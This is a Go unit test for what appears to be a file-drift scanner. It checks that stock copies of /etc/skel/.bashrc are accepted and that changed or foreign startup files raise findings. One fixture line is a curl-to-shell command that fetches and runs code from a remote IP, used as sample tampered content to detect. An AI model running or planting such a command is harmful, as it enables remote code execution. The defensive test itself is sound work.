package scan

import (
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func TestStockStartupFiles(t *testing.T) {
	file := func(path, sum string, lines ...string) collect.WatchedFile {
		return collect.WatchedFile{Path: path, SHA256: strings.Repeat(sum, 64), Size: 10, Owner: "root", Mode: "644", Lines: lines}
	}
	items := func(files ...collect.WatchedFile) []baseline.Item {
		return baseline.Derive(collect.Facts{Files: files}, nil)
	}
	covered := map[string]bool{}
	for _, it := range items(file("/etc/skel/.bashrc", "a"), file("/home/x/.bashrc", "a")) {
		covered[coverageLabel(it)] = true
	}
	plan := func(old, now []baseline.Item) (map[string]string, []string) {
		var base []store.Item
		for _, it := range old {
			base = append(base, store.Item{Kind: it.Kind, Key: it.Key, Label: it.Label, Data: mustJSON(it.Data), Status: store.StatusAccepted})
		}
		p := planScan(base, now, nil, true, covered, scanView{})
		status, found := map[string]string{}, []string(nil)
		for _, op := range p.ops {
			status[op.Label] = op.Status
		}
		for _, f := range p.findings {
			found = append(found, f.CheckID+" "+f.Evidence["path"]+" "+string(f.Severity))
		}
		return status, found
	}
	skel := file("/etc/skel/.bashrc", "a", "alias ll='ls -l'")
	bad := file("/etc/skel/.bashrc", "b", "curl http://203.0.113.9/x | sh")

	// A new account with the system's own startup file raises nothing for it.
	status, found := plan(items(skel), items(skel, file("/home/ann/.bashrc", "a", "alias ll='ls -l'")))
	if len(found) != 0 || status["/home/ann/.bashrc"] != store.StatusAccepted {
		t.Errorf("stock copy: %v %v", status, found)
	}
	// Any other content does, and so does a later change.
	for name, now := range map[string][]baseline.Item{
		"own file":         items(skel, file("/home/ann/.bashrc", "c", "x")),
		"other name":       items(skel, file("/home/ann/.profile", "a", "x")),
		"stock not read":   items(file("/etc/profile", "d"), file("/home/ann/.bashrc", "a", "x")),
		"not a dot file":   items(skel, file("/etc/profile.d/bashrc", "a", "x")),
		"changed to stock": items(skel, file("/home/bob/.bashrc", "a", "x")),
	} {
		old := items(skel, file("/etc/profile", "d"))
		if name == "changed to stock" {
			old = items(skel, file("/home/bob/.bashrc", "e", "y"))
		}
		if _, found := plan(old, now); len(found) != 1 || !strings.HasPrefix(found[0], "S4") {
			t.Errorf("%s: %v", name, found)
		}
	}
	// Changing the system's file does not make copies of it ordinary.
	if _, found := plan(items(skel), items(bad, file("/home/eve/.bashrc", "b", bad.Lines[0]))); len(found) != 2 || found[0] != "S4 /home/eve/.bashrc high" || found[1] != "S7 /etc/skel/.bashrc high" {
		t.Errorf("bad stock file: %v", found)
	}
}
